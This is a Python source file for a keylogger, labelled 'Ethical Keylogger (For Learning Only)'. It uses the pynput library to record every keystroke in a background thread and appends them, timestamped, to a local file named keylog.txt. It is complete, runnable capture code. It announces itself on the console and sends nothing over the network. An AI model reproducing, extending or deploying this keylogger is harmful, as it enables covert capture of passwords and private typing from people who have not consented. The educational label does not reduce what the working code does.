import pynput.keyboard                          # library to listen keyboard events
import threading                                # to run the logger in background
import datetime                                 # for timestamps
import os                                       # for file handling

# -------------------------------------------------------
#  GLOBAL VARIABLES
# -------------------------------------------------------
log_file = "keylog.txt"                         # file to save captured keys
logging_buffer = ""                             # stores typed keys temporarily
buffer_limit = 50                               # write to file every 50 chars

# -------------------------------------------------------
#  FUNCTION: write buffer to file
# -------------------------------------------------------
def write_to_file(text):                        # saves collected keystrokes
    with open(log_file, "a") as f:              # open file in append mode
        timestamp = datetime.datetime.now()      # get time when writing
        f.write(f"\n[{timestamp}] ")            # write time before the keys
        f.write(text)                           # write the buffer text

# -------------------------------------------------------
#  FUNCTION: process each typed key
# -------------------------------------------------------
def process_key(key):                           # called whenever user types a key
    global logging_buffer                        # use external buffer variable

    try:
        logging_buffer += key.char               # normal character keys
    except:
        logging_buffer += f" <{key}> "           # special keys like ENTER, SPACE

    # If buffer reaches limit, save to file
    if len(logging_buffer) >= buffer_limit:
        write_to_file(logging_buffer)            # write text to disk
        logging_buffer = ""                      # clear buffer

# -------------------------------------------------------
#  FUNCTION: key press callback
# -------------------------------------------------------
def on_press(key):                              # listener calls this on key press
    process_key(key)                             # forward event to processing func

# -------------------------------------------------------
#  FUNCTION: start keylogger listener
# -------------------------------------------------------
def start_listener():                           # main listener runner
    with pynput.keyboard.Listener(on_press=on_press) as listener:
        listener.join()                         # this keeps listening forever

# -------------------------------------------------------
#  FUNCTION: run logger in background thread
# -------------------------------------------------------
def start_keylogger():                          # runs the listener in a new thread
    thread = threading.Thread(target=start_listener)  # prepare background thread
    thread.daemon = True                         # daemon → closes with main program
    thread.start()                               # start the thread
    print("Keylogger started in background...")  # user info

# -------------------------------------------------------
#  MAIN PROGRAM
# -------------------------------------------------------
if __name__ == "__main__":                      # script starting point
    print("=== Ethical Keylogger (For Learning Only) ===")
    print(f"Logging keys to: {log_file}")        # show where keys are stored

    if os.path.exists(log_file):                # if previous log exists
        print("Old log file found, appending...") # notify user
    else:
        print("No previous log found, creating new file.") # new log

    start_keylogger()                           # start listener

    # Keep main program alive
    try:
        while True:                              # infinite loop to keep app running
            pass                                 # do nothing (listener runs in background)
    except KeyboardInterrupt:                    # handle Ctrl+C exit
        print("\nKeylogger stopped by user.")    # user feedback
        if logging_buffer != "":                 # if last buffer has data
            write_to_file(logging_buffer)        # save final keystrokes
        print("All data saved.")                 # confirm saved
